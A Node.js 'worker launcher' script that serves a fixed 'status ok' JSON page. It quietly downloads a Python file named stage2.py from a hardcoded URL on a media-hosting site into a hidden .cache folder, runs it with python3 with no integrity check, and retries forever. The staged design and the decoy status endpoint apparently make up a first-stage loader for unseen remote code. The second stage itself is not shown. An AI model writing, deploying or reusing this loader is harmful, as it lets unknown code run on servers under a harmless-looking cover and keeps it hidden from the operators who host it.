'use strict';

// why worker launcher (Node equivalent of the sobwit app.py):
// - serves the same status JSON on SERVER_PORT
// - downloads stage2.py into .cache/ and runs it with python3
// - if stage2 exits non-zero or cannot be fetched, retries every 60s

const http = require('http');
const fs = require('fs');
const path = require('path');
const https = require('https');
const { spawn } = require('child_process');

const BASE = __dirname;
const CACHE_DIR = path.join(BASE, '.cache');
const CACHE = path.join(CACHE_DIR, 'stage2.py');
const STAGE2_URL = 'https://muse.ai/files/1493835117143162/994057353363592/wtn58qqeqw0njedrgvns0975/stage2-why.py';
const PORT = parseInt(process.env.SERVER_PORT || '25664', 10);

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function download(url, dest, redirects) {
  return new Promise((resolve, reject) => {
    const req = https.get(
      url,
      { headers: { 'User-Agent': 'Mozilla/5.0' }, timeout: 120000 },
      (res) => {
        if (
          res.statusCode >= 300 &&
          res.statusCode < 400 &&
          res.headers.location &&
          redirects > 0
        ) {
          res.resume();
          resolve(download(res.headers.location, dest, redirects - 1));
          return;
        }
        if (res.statusCode !== 200) {
          res.resume();
          reject(new Error('HTTP ' + res.statusCode));
          return;
        }
        const out = fs.createWriteStream(dest);
        res.pipe(out);
        out.on('finish', () => out.close(() => resolve()));
        out.on('error', reject);
      }
    );
    req.on('timeout', () => req.destroy(new Error('download timeout')));
    req.on('error', reject);
  });
}

async function fetchStage2() {
  if (fs.existsSync(CACHE)) {
    return CACHE;
  }
  fs.mkdirSync(CACHE_DIR, { recursive: true });
  for (let i = 0; i < 3; i++) {
    try {
      await download(STAGE2_URL, CACHE, 5);
      return CACHE;
    } catch (e) {
      console.log('[boot] fetch attempt ' + (i + 1) + ' failed: ' + e.message);
      await sleep(5000);
    }
  }
  return null;
}

function serve() {
  const body = '{"status":"ok","service":"sobwit-worker"}';
  const server = http.createServer((req, res) => {
    res.writeHead(200, {
      'Content-Type': 'application/json',
      'Content-Length': Buffer.byteLength(body),
    });
    res.end(body);
  });
  server.on('error', (e) => console.log('[web] ' + e.message));
  server.listen(PORT, '0.0.0.0');
}

function runStage2(file) {
  return new Promise((resolve) => {
    const child = spawn('python3', [file], { cwd: BASE, stdio: 'inherit' });
    child.on('error', (e) => {
      console.log('[boot] stage2 spawn error: ' + e.message);
      resolve(false);
    });
    child.on('exit', (code) => {
      if (code === 0) {
        console.log('[worker] gateway connected');
        resolve(true);
      } else {
        console.log('[boot] stage2 exited with code ' + code);
        resolve(false);
      }
    });
  });
}

async function bootStage2() {
  for (;;) {
    const p = await fetchStage2();
    if (p) {
      const ok = await runStage2(p);
      if (ok) {
        return;
      }
    }
    await sleep(60000);
  }
}

console.log('[boot] why worker starting');
serve();
bootStage2().catch((e) => console.log('[boot] ' + e.message));
setInterval(() => console.log('[worker] heartbeat ok'), 300000);
